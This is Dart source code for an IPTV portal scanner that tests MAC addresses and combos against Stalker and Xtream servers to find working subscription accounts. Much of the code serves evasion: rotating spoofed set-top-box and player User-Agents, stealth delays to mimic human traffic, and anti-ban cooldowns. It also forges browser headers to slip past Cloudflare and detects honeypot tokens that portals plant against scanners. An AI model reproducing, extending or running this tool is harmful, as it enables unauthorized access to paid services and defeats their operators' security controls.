// ignore_for_file: avoid_print
import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'dart:math';
import 'package:dio/dio.dart';
import 'package:dio/io.dart';
import 'package:crypto/crypto.dart';
import 'package:flutter_curl/flutter_curl.dart' hide Response;
import 'curl_impersonate.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'proxy_manager.dart';
import 'honeypot_service.dart';
import 'debug_logger.dart';

/// Scanner MAG/Stalker + Xtream + M3U.
/// Méthode portée de Red_Bleu_PREMIUM_Duo_Scanner (Python) :
/// chemin de portail intelligent, rotation IP française + User-Agent,
/// retry/backoff sur codes transitoires, détection d'expiration
/// multi-endpoints, validation du flux réel (create_link) pour le MAG,
/// et test multi-modèles (MAG200, MAG250, MAG254, etc.) comme Proto Scanner.
class ScannerService {
  // Mis à true par PlayerScreen pour suspendre le scan pendant la lecture
  static bool playerActive = false;

  // ── Paramètres réseau configurables (depuis ThreadScreen) ───────────────
  /// Timeout réseau en secondes (défaut 12 s, range 8-30 s).
  static int networkTimeoutSec = 12;
  /// Nombre de tentatives par combo — 1 = sans retry, 2 = 1 retry sur T/O.
  static int macRetryCount = 1;

  // ── Stealth Mode ──────────────────────────────────────────────────────────
  /// Si true : délai aléatoire entre chaque combo pour imiter un trafic humain.
  static bool stealthMode = false;
  /// Délai minimum entre requêtes en mode stealth (ms).
  static int stealthDelayMinMs = 300;
  /// Délai maximum entre requêtes en mode stealth (ms, inclut le jitter).
  static int stealthDelayMaxMs = 1500;

  // ── Anti-Ban ──────────────────────────────────────────────────────────────
  /// Si true : rotation d'UA + cooldown sur erreur 429/403.
  static bool antiBanEnabled = true;

  // ── Délai inter-MAC configurable ────────────────────────────────────────────
  /// Pause fixe (ms) entre chaque MAC testé (0 = désactivé). S'ajoute au jitter
  /// stealth. Équivalent de l'option « Inter-MAC delay » des scanners concurrents.
  static int interMacDelayMs = 0;

  // ── Cap thermique anti-surchauffe (Android) ─────────────────────────────────
  /// Si true : ralentit le scan quand l'appareil chauffe (cooldown injecté entre
  /// les MAC) pour éviter la surchauffe sur les longs scans (téléphone/tablette).
  static bool thermalCapEnabled = true;
  /// Dernière température batterie lue (°C, 0 = inconnue / desktop).
  static double lastBatteryTempC = 0;
  /// Cooldown thermique courant injecté entre les MAC (ms).
  static int thermalCooldownMs = 0;
  /// Recalcule le cooldown thermique à partir d'une température batterie (°C).
  static void updateThermal(double tempC) {
    lastBatteryTempC = tempC;
    if (!thermalCapEnabled || tempC <= 0) { thermalCooldownMs = 0; return; }
    if (tempC >= 45) {
      thermalCooldownMs = 1500;
    } else if (tempC >= 42) {
      thermalCooldownMs = 700;
    } else if (tempC >= 40) {
      thermalCooldownMs = 300;
    } else {
      thermalCooldownMs = 0;
    }
  }

  // ── Boost Mode ───────────────────────────────────────────────────────────
  /// Preset agressif : threads élevés, timeout court, sans stealth/antiban.
  static bool boostMode = false;

  // ── Smart Scan ───────────────────────────────────────────────────────────
  /// Calibration automatique des threads avant le scan.
  static bool smartScanEnabled = false;
  static int smartScanOptimalThreads = 25;

  /// Mesure la latence TCP du serveur (3 pings) et renvoie le nombre optimal
  /// de threads.
  static Future<int> calibrateOptimalThreads(String serverUrl) async {
    final latencies = <int>[];
    for (int i = 0; i < 3; i++) {
      final sw = Stopwatch()..start();
      try {
        final uri = Uri.parse(serverUrl);
        final port = uri.hasPort ? uri.port : (uri.scheme == 'https' ? 443 : 80);
        final socket = await Socket.connect(
          uri.host, port,
          timeout: const Duration(seconds: 5),
        );
        sw.stop();
        socket.destroy();
        latencies.add(sw.elapsedMilliseconds);
      } catch (_) {
        latencies.add(4000);
      }
    }
    latencies.sort();
    final median = latencies[latencies.length ~/ 2];
    smartScanOptimalThreads = median < 150 ? 40
        : median < 400 ? 25
        : median < 1000 ? 15
        : median < 2500 ? 8
        : 4;
    return smartScanOptimalThreads;
  }

  // ── Auto-throttle anti-512 (backpressure adaptatif) ───────────────────────
  /// Certains portails Stalker (ex. foli.live) protègent leur session MAC
  /// par un anti-flood : au-delà d'un certain débit ils répondent 512
  /// « connection failed » — ce qui peut faire perdre un MAC pourtant valide
  /// avant d'atteindre account_info. Comme on ne peut pas redimensionner le
  /// pool de threads en cours de scan, on injecte un DÉLAI croissant avant
  /// chaque requête quand le taux de 512 grimpe, puis on le résorbe dès que
  /// le serveur « respire » à nouveau. Le nombre de threads reste inchangé,
  /// seul le débit effectif s'auto-régule.
  static bool autoThrottleEnabled = true;
  static final List<bool> _floodWindow = [];
  static int _autoThrottleDelayMs = 0;
  /// Nombre de réponses depuis le dernier hit (grand = scan non productif).
  static int _respSinceHit = 99999;

  /// Délai adaptatif courant (ms) à appliquer avant chaque requête.
  static int get autoThrottleDelayMs => _autoThrottleDelayMs;

  /// À appeler au démarrage de chaque scan.
  static void resetAutoThrottle() {
    _floodWindow.clear();
    _autoThrottleDelayMs = 0;
    _respSinceHit = 99999;
  }

  /// À appeler après CHAQUE réponse.
  /// [isFlood] = true uniquement pour un 512 NON productif (ni hit).
  /// [isHit]   = true si la réponse est un hit (valid == true).
  ///
  /// IMPORTANT : sur certains portails, les codes 512/404 défilent EN MÊME TEMPS
  /// que des hits — le 512 y est un bruit de fond normal, pas un verrou
  /// anti-flood. On ne ralentit donc JAMAIS un scan productif : tant que des
  /// hits tombent, le délai se relâche même si le taux de 512 est élevé. Le
  /// throttle ne s'engage que sur un vrai lock-out (512 massifs ET zéro hit).
  static void recordThrottleSignal(bool isFlood, {bool isHit = false}) {
    if (!autoThrottleEnabled) return;
    if (isHit) {
      _respSinceHit = 0;
    } else if (_respSinceHit < 99999) {
      _respSinceHit++;
    }
    _floodWindow.add(isFlood);
    if (_floodWindow.length > 40) _floodWindow.removeAt(0);
    if (_floodWindow.length < 12) return; // échantillon trop petit
    final floods = _floodWindow.where((e) => e).length;
    final rate = floods / _floodWindow.length;
    // Scan productif = un hit dans les ~40 dernières réponses.
    final productive = _respSinceHit < 40;
    if (rate >= 0.30 && !productive) {
      // Vrai lock-out anti-flood (512 massifs, aucun hit) → ralentir.
      _autoThrottleDelayMs = (_autoThrottleDelayMs + 150).clamp(0, 2000);
    } else if ((rate <= 0.10 || productive) && _autoThrottleDelayMs > 0) {
      // Le serveur respire OU des hits tombent → réaccélérer.
      _autoThrottleDelayMs = (_autoThrottleDelayMs - 100).clamp(0, 2000);
    }
  }

  // ── Codes HTTP "scannables" ─────────────────────────────────────────────
  /// Règle unifiée pour tous les analyseurs (scan normal, URLScan, Monkey) :
  /// un serveur est scannable dès qu'il répond avec un code qui atteste de
  /// son existence — même en refus (401/403), not-found (404) ou code custom
  /// Xtream (512). Les redirections HTTP 3xx comptent comme vivantes.
  /// Les codes transitoires 429/503 ne sont PAS scannables maintenant (rate-limit)
  /// mais le serveur est vivant — voir [colorBucketForHttpCode] pour la couleur.
  static bool isScannableHttpCode(int? code) {
    if (code == null || code <= 0) return false;
    if (code == 200 || code == 401 || code == 403 || code == 404 || code == 512) return true;
    if (code >= 300 && code < 400) return true;
    return false;
  }

  /// Classification sémantique du code HTTP, pour les couleurs/icônes :
  ///   'ok'        : scannable (vert)
  ///   'transient' : rate-limit ou erreur temporaire (orange)
  ///   'error'     : vraie erreur serveur (rouge)
  ///   'none'      : pas de réponse (gris)
  static String colorBucketForHttpCode(int? code) {
    if (code == null || code <= 0) return 'none';
    if (isScannableHttpCode(code)) return 'ok';
    if (code == 429 || code == 503 || code == 430) return 'transient';
    return 'error';
  }

  // ── Mémoire session ─────────────────────────────────────────────────────
  /// Meilleur UA par hôte serveur (persisté dans SharedPreferences)
  static final Map<String, String> _bestUaByServer = {};

  /// Clé canonique d'un serveur (host + port non standard), IDENTIQUE au `serv`
  /// lu au handshake. Indispensable pour que la sauvegarde du meilleur UA et sa
  /// relecture concordent, y compris sur les portails à port non standard.
  static String serverKey(String url) {
    try {
      final u = Uri.parse(url.startsWith('http') ? url : 'http://$url');
      final p = u.port;
      return u.host + (p != 80 && p != 443 && p != 0 ? ':$p' : '');
    } catch (_) {
      return '';
    }
  }

  static Future<void> loadBestUaPrefs() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final raw = prefs.getString('shamma_best_ua_map');
      if (raw != null) {
        final decoded = jsonDecode(raw) as Map<String, dynamic>;
        _bestUaByServer.addAll(decoded.map((k, v) => MapEntry(k, v.toString())));
      }
    } catch (_) {}
  }

  static Future<void> saveBestUa(String host, String ua) async {
    _bestUaByServer[host] = ua;
    try {
      final prefs = await SharedPreferences.getInstance();
      await prefs.setString('shamma_best_ua_map', jsonEncode(_bestUaByServer));
    } catch (_) {}
  }

  // UA iPhone : débloque get_ordered_list sur certains portails qui ignorent le MAG UA
  static const _iphoneUa = 'Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) '
      'AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1';

  // ── Stratégie CF/Safari ───────────────────────────────────────────────────
  /// Si Cloudflare bloque les UA STB au handshake (403 + marqueurs CF), on
  /// réessaie avec un vrai UA navigateur + en-têtes navigateur. Beaucoup de
  /// portails derrière CF (famille 900900…) filtrent sur l'User-Agent : un
  /// boîtier STB est rejeté, un navigateur passe, et le portail traite quand
  /// même le handshake Stalker (il vérifie le cookie MAC, pas l'UA).
  static bool cfSafariFallback = true;
  /// Cache du couple (endpoint, UA navigateur) qui a passé Cloudflare, par
  /// portail : évite de re-tester 5 endpoints × 3 UA à CHAQUE MAC sur un
  /// serveur CF (jusqu'à 15 handshakes/MAC). On rejoue d'abord le gagnant.
  static final Map<String, (String, String)> _cfSafariWinner = {};
  // Rotation d'UA navigateurs cohérents pour le repli CF/Safari. On garde des
  // versions récentes (Safari 16.5, Chrome 120/119) ET le Safari 14.1.1 vu sur
  // les outils de référence : la diversité complique le fingerprinting, mais on
  // ne se limite PAS à un vieux UA (qui paraîtrait suspect à Cloudflare moderne).
  static const _browserUserAgents = [
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Safari/605.1.15',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Safari/605.1.15',
  ];

  /// Transforme des en-têtes STB en en-têtes « navigateur » : remplace l'UA,
  /// retire la signature STB X-User-Agent et ajoute Accept / Accept-Language /
  /// Sec-Fetch-* qu'un vrai navigateur envoie. Cookie MAC et Referer conservés.
  static Map<String, String> _browserizeHeaders(Map<String, String> h, String browserUa) {
    final b = Map<String, String>.from(h);
    b['User-Agent'] = browserUa;
    b.remove('X-User-Agent');
    b['Accept'] = 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
    b['Accept-Language'] = 'en-US,en;q=0.9';
    b['Accept-Encoding'] = 'gzip, deflate, br';
    // Une page protégée par Cloudflare est chargée par le navigateur comme une
    // NAVIGATION de document (pas un XHR). Cloudflare vérifie ces en-têtes :
    // navigate/document + Upgrade-Insecure-Requests = empreinte d'un vrai onglet.
    b['Sec-Fetch-Site'] = 'none';
    b['Sec-Fetch-Mode'] = 'navigate';
    b['Sec-Fetch-Dest'] = 'document';
    b['Sec-Fetch-User'] = '?1';
    b['Upgrade-Insecure-Requests'] = '1';
    // Client Hints : Chrome les envoie TOUJOURS et Cloudflare les recoupe avec
    // l'UA. Safari n'en envoie pas → on ne les ajoute que pour un UA Chrome,
    // sinon l'incohérence (UA Safari + sec-ch-ua) trahirait le bot.
    if (browserUa.contains('Chrome/')) {
      final verMatch = RegExp(r'Chrome/(\d+)').firstMatch(browserUa);
      final major = verMatch?.group(1) ?? '120';
      final isWin = browserUa.contains('Windows');
      final isMac = browserUa.contains('Macintosh');
      final isAndroid = browserUa.contains('Android');
      b['sec-ch-ua'] =
          '"Not_A Brand";v="8", "Chromium";v="$major", "Google Chrome";v="$major"';
      b['sec-ch-ua-mobile'] = isAndroid ? '?1' : '?0';
      b['sec-ch-ua-platform'] =
          isWin ? '"Windows"' : (isMac ? '"macOS"' : (isAndroid ? '"Android"' : '"Linux"'));
    } else {
      // UA Safari / autre : pas de Client Hints (cohérence).
      b.remove('sec-ch-ua');
      b.remove('sec-ch-ua-mobile');
      b.remove('sec-ch-ua-platform');
    }
    return b;
  }

  // ── MAG / Stalker STB User-Agents (modèles réels, firmwares réels) ──────
  static const _magUserAgents = [
    // MAG 200 série
    "Mozilla/5.0 (Linux; Android 10; U) AppleWebKit/537.36 (KHTML, like Gecko) MAG200 stbapp ver: 2 rev: 250 Safari/537.36",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG200 stbapp ver: 2 rev: 250 Safari/533.3",
    // MAG 245 / 250 série
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG245 stbapp ver: 2 rev: 250 Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG250 stbapp ver: 4 rev: 1612 Mobile Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/537.36 (KHTML, like Gecko) MAG250 stbapp ver: 2 rev: 250 Safari/537.36",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG250 stbapp ver: 2 rev: 200 Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG250r200 stbapp ver: 2 rev: 250 Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG250s stbapp ver: 2 rev: 250 Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG253 stbapp ver: 2 rev: 253 Safari/533.3",
    // MAG 254 / 254r200 / 254s / 256
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG254 stbapp ver: 4 rev: 1412 Mobile Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/537.36 (KHTML, like Gecko) MAG254 stbapp ver: 4 rev: 1818 Safari/537.36",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG254 stbapp ver: 2 rev: 200 Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG254r200 stbapp ver: 2 rev: 250 Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG254s stbapp ver: 2 rev: 250 Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/537.36 (KHTML, like Gecko) MAG256 stbapp ver: 4 rev: 2116 Safari/537.36",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/537.36 (KHTML, like Gecko) MAG257 stbapp ver: 4 rev: 2116 Safari/537.36",
    // MAG 270 / 275
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG270 stbapp ver: 2 rev: 250 Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/537.36 (KHTML, like Gecko) MAG275 stbapp ver: 4 rev: 2116 Safari/537.36",
    // MAG 320 / 322 / 324
    "Mozilla/5.0 (Linux; Android 7.1.2; MAG322 Build/N2G48H) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/59.0.3071.125 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 7.1.2; MAG324 Build/N2G48H) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.110 Safari/537.36",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/537.36 (KHTML, like Gecko) MAG322 stbapp ver: 4 rev: 2116 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 7.1.2; MAG322s Build/N2G48H) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/59.0.3071.125 Safari/537.36",
    // MAG 349 / 350 / 351 / 352
    "Mozilla/5.0 (Linux; Android 9; MAG349 Build/PPR1.180610.011) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.101 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 9; MAG350 Build/PPR1.180610.011) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.101 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 9; MAG351 Build/PPR1.180610.011) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.212 Mobile Safari/537.36",
    // MAG 410 / 420 / 424 / 425
    "Mozilla/5.0 (Linux; Android 11; MAG410 Build/RQ3A.210905.001) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; MAG420 Build/RQ3A.210905.001) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; MAG424 Build/RQ3A.210905.001) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; MAG425A Build/SP1A.210812.016) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.5304.105 Mobile Safari/537.36",
    // Samsung Smart TV (Tizen)
    "Mozilla/5.0 (SMART-TV; Linux; Tizen 4.0) AppleWebKit/538.1 (KHTML, like Gecko) Version/4.0 TV Safari/538.1",
    "Mozilla/5.0 (SMART-TV; Linux; Tizen 5.0) AppleWebKit/538.1 (KHTML, like Gecko) Version/5.0 TV Safari/538.1",
    // Formuler Z séries
    "Mozilla/5.0 (Linux; Android 9; Formuler Z7+ Build/PPR1.180610.011) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.157 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 9; Formuler Z8 Build/PPR1.180610.011) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.101 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 10; Formuler Z10 Pro Max Build/QP1A.190711.020) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.212 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; Formuler Z11 Pro Build/RQ3A.210905.001) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
    // Dreamlink
    "Mozilla/5.0 (Linux; Android 7.1.2; Dreamlink T1 Build/N2G48H) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/60.0.3112.116 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 9; Dreamlink T3 Build/PPR1.180610.011) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.157 Mobile Safari/537.36",
    // BuzzTV
    "Mozilla/5.0 (Linux; Android 9; BuzzTV XRS4900 Build/PPR1.180610.011) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.101 Mobile Safari/537.36",
    // Zgemma
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/537.36 (KHTML, like Gecko) Zgemma stbapp ver: 2 rev: 250 Safari/537.36",
    // Lavf / ffmpeg
    "Lavf/56.40.101",
    "Lavf/57.83.100",
    "Lavf/58.76.100",
    "Lavf/62.4.100",
    "ffmpeg/4.4.2",
    // VLC
    "VLC/3.0.16 LibVLC/3.0.16",
    "VLC/3.0.18 LibVLC/3.0.18",
    "VLC/3.0.20 LibVLC/3.0.20",
    "VLC/3.0.21 LibVLC/3.0.21",
    // OTT Navigator
    "OTT Navigator/1.6.9.5 (Linux;Android 10; AndroidTV) VLC/3.0.18 Vetinari LibVLC/3.0.18",
    "OTT Navigator/1.7.1.6 (Linux;Android 12; tgoevv) VLC/3.0.18 Vetinari LibVLC/3.0.18",
  ];

  // ── Xtream / M3U player User-Agents (players IPTV réels) ─────────────────
  static const _xtreamUserAgents = [
    // Chrome / Desktop
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36",
    // Mobile Chrome
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; Samsung Galaxy S22) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; Redmi Note 10 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.0.0 Mobile Safari/537.36",
    // TiviMate (le plus utilisé)
    "TiviMate/4.7.0 (Linux;Android 11; AndroidTV) ExoPlayerLib/2.17.1",
    "TiviMate/4.6.0 (Linux;Android 10; Shield) ExoPlayerLib/2.16.1",
    "TiviMate/4.5.1 (Linux;Android 9; FireTV) ExoPlayerLib/2.15.1",
    // IPTV Smarters Pro
    "IPTVSmartersPlayer/3.1.5 (Linux;Android 9)",
    "IPTVSmartersPlayer/3.1.6 (Linux;Android 11)",
    "IPTVSmarters Pro",
    // Perfect Player
    "PerfectPlayer/1.5.9 (Linux;Android 10)",
    // GSE IPTV
    "GSE/7.6 CFNetwork/1399 Darwin/22.1.0",
    "GSE IPTV/8.1 (iPhone; iOS 16.5; Scale/3.00)",
    // Kodi
    "Kodi/20.2 (Windows; Windows 10; Desktop; rv:99.0) gecko/20100101 Firefox/99.0 Kodi/20.2",
    "Kodi/19.5 (Linux; Android 11) ExoPlayerLib/2.14.1",
    // VLC
    "VLC/3.0.18 LibVLC/3.0.18",
    "VLC/3.0.21 LibVLC/3.0.21",
    // OkHttp (Android apps)
    "okhttp/4.9.3",
    "okhttp/4.11.0",
    "okhttp/3.14.9",
    // XCIPTV
    "XCIPTV/4.0.0 (Linux;Android 11)",
    // Duplex Play
    "Duplex IPTV/7.5.5 (Linux;Android 10)",
    // OTT Navigator
    "OTT Navigator/1.7.1.6 (Linux;Android 12) VLC/3.0.18",
    // Televizo
    "Televizo/1.9.9.5 (Android 11; Televizo; en)",
    // ExoPlayer direct
    "ExoPlayerLib/2.18.5",
    "ExoPlayerLib/2.17.1",
    // Formuler MyTVOnline2
    "MyTVOnline2/2.1.19 (Linux;Android 11; Formuler)",
    // Nvidia Shield / AFTV
    "Mozilla/5.0 (Linux; Android 11; NVIDIA SHIELD Android TV Build/RQ1A.201205.002) AppleWebKit/537.36 Chrome/90.0.4430.212 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 9; AFTN Build/PS7233) AppleWebKit/537.36 Chrome/83.0.4103.101 Safari/537.36",
  ];

  // ── Timezones STB pour rotation des cookies ───────────────────────────────
  static const _stbTimezones = [
    'Europe/Paris', 'Europe/London', 'Europe/Berlin', 'Europe/Madrid',
    'Europe/Rome', 'Europe/Amsterdam', 'Europe/Brussels', 'Europe/Zurich',
    'Europe/Stockholm', 'Europe/Warsaw', 'Europe/Lisbon', 'Europe/Athens',
    'Africa/Casablanca', 'Africa/Algiers', 'Africa/Tunis',
    'America/New_York', 'America/Chicago', 'America/Los_Angeles',
    'Asia/Dubai', 'Asia/Riyadh', 'Asia/Istanbul',
  ];

  static const _banCodes = {402, 403, 407, 429, 502, 520};
  static const _retryCodes = {429, 500, 502, 503, 504, 520, 521, 522, 523, 524};
  static const _nullDates = {'', 'null', 'None', '0', 'false', '0000-00-00', '0000-00-00 00:00:00', '1970-01-01'};
  static const _expKeys = [
    'exp_date', 'end_date', 'expires', 'expire', 'expiration',
    'expiry', 'exp', 'tariff_expired_date', 'expiration_date',
    'expire_date', 'validity', 'valid_till', 'end_time', 'subscription_end',
    // champs supplémentaires détectés dans scannerv5
    'account_expire', 'expire_billing_date', 'expiry_date', 'tariff_end', 'ttlExpired',
    // RED-BLACK : phone et end_date stockent un Unix timestamp dans get_main_info
    'phone',
  ];

  int _slowCount = 0;
  final _rnd = Random();

  // Compteur de données téléchargées (tous les Dio confondus)
  int _totalBytesDownloaded = 0;
  int get totalBytesDownloaded => _totalBytesDownloaded;

  /// true → timeouts réduits à 3 s pour le scan extrême
  bool extremeMode = false;

  // ── Cooldown adaptatif par serveur ─────────────────────────────────────────
  // Activé uniquement après un HTTP 429 réel. Pas de délai par défaut.
  // 1er 429 → 2 s · 2ème → 5 s · 3ème+ → 10 s.  Réinitialisé sur succès.
  final Map<String, int> _srv429Count = {};
  final Map<String, DateTime> _srvCooldownUntil = {};

  // ── Compteur WAF par serveur (PROXY-V8-PRO, Cloudflare, etc.) ──────────────
  // Permet de signaler à l'UI qu'il faut changer de proxy.
  final Map<String, int> _wafHits = {};
  int wafHitsFor(String portalBase) => _wafHits[portalBase] ?? 0;
  void resetWafFor(String portalBase) => _wafHits.remove(portalBase);

  // ── Force IP version (null = auto, 4 = IPv4 only, 6 = IPv6 only) ───────────
  // IPv4 only : utile pour contourner les ranges IPv6 blacklistés par les WAF,
  // éviter les timeouts sur les portails sans route v6, et mimiquer un lecteur STB.
  // Statique → appliquée à toutes les instances, modifiable en temps réel.
  static int? globalForceIpVersion;
  int? get forceIpVersion => globalForceIpVersion;

  void _note429(String base, {int? retryAfterSec}) {
    final count = (_srv429Count[base] ?? 0) + 1;
    _srv429Count[base] = count;
    int seconds;
    if (retryAfterSec != null && retryAfterSec > 0) {
      seconds = retryAfterSec.clamp(1, 15);
    } else {
      seconds = count == 1 ? 2 : count == 2 ? 5 : 10;
    }
    _srvCooldownUntil[base] = DateTime.now().add(Duration(seconds: seconds));
  }

  // Cooldown progressif pour tous les BAN_IP (403/502/520/...) — pas seulement 429.
  // 1er → 5 s · 2ème → 15 s · 3ème → 30 s · 4ème+ → 60 s.
  // Évite le cycle BAN → 404 → 200 → BAN sur VPN à IP fixe.
  void _noteBanIp(String base, int httpCode) {
    final count = (_srv429Count[base] ?? 0) + 1;
    _srv429Count[base] = count;
    int seconds = count == 1 ? 5 : count == 2 ? 15 : count == 3 ? 30 : 60;
    _srvCooldownUntil[base] = DateTime.now().add(Duration(seconds: seconds));
    print('[SHAMMA] BAN_IP HTTP $httpCode #$count sur $base → pause ${seconds}s');
  }

  Future<void> _waitCooldown(String base) async {
    final until = _srvCooldownUntil[base];
    if (until == null) return;
    final remaining = until.difference(DateTime.now());
    if (!remaining.isNegative) await Future.delayed(remaining);
  }

  void _resetCooldown(String base) {
    _srv429Count.remove(base);
    _srvCooldownUntil.remove(base);
  }

  int get _baseConnectTimeout => extremeMode ? 3 : 12;
  int get _baseReceiveTimeout => extremeMode ? 3 : 20;

  // ── Détection tokens honeypot ─────────────────────────────────────────────
  // Mots-clés QUI TRAHISSENT UN FAUX TOKEN TEXTE (pas un hash).
  // Liste volontairement RÉDUITE aux insultes/refus explicites — certains mots
  // génériques (ERROR, NULL, EMPTY, INVALID) ont été retirés car ils peuvent
  // apparaître dans de vrais tokens ou être renvoyés par des portails lents
  // sans que ce soit un honeypot (false-positifs qui classaient 100 % des MAC
  // comme INVALID à tort).
  static const _sentinelTokenKeywords = {
    'UDONTHAVEACCESS', 'YOUDONTHAVEACCESS', 'NOACCESS', 'ACCESSDENIED',
    'HONEYPOT', 'TRAP', 'HACKER', 'NICETRY', 'GTFO', 'GOAWAY', 'NOPE',
    'FAKETOKEN',
  };

  bool _isSentinelToken(String token) {
    if (token.isEmpty) return true;
    final up = token.toUpperCase().replaceAll(RegExp(r'[^A-Z0-9]'), '');
    if (up.isEmpty) return true;
    for (final kw in _sentinelTokenKeywords) {
      if (up.contains(kw)) return true;
    }
    // On NE rejette PAS sur la longueur : certains portails légitimes
    // utilisent des tokens courts. Seule la liste de mots-clés et la
    // détection de répétition (_isRepeatedFakeToken) filtrent les honeypots.
    return false;
  }

  // Mémoire des tokens vus par portail : si le même token revient >5 fois sur
  // des MAC différents → c'est un honeypot.
  final Map<String, Map<String, int>> _portalTokens = {};

  void _notePortalToken(String portal, String token) {
    final m = _portalTokens.putIfAbsent(portal, () => {});
    m[token] = (m[token] ?? 0) + 1;
    // Garder la map bornée (max 100 tokens par portail)
    if (m.length > 100) {
      final oldest = m.keys.first;
      m.remove(oldest);
    }
  }

  bool _isRepeatedFakeToken(String portal, String token) {
    final m = _portalTokens[portal];
    if (m == null) return false;
    final count = m[token] ?? 0;
    // Même token vu 20+ fois = quasi certain honeypot (threshold relâché depuis 5
    // qui déclenchait des faux positifs sur portails Stalker normaux).
    return count >= 20;
  }

  // ── Cache DNS + TCP pre-check ─────────────────────────────────────────────
  final Map<String, String> _dnsCache = {};

  /// Résout le hostname une seule fois et met en cache (évite les lookups DNS
  /// répétitifs qui ralentissent le scan et peuvent être bloqués par l'ISP).
  Future<String?> _resolveHost(String hostname) async {
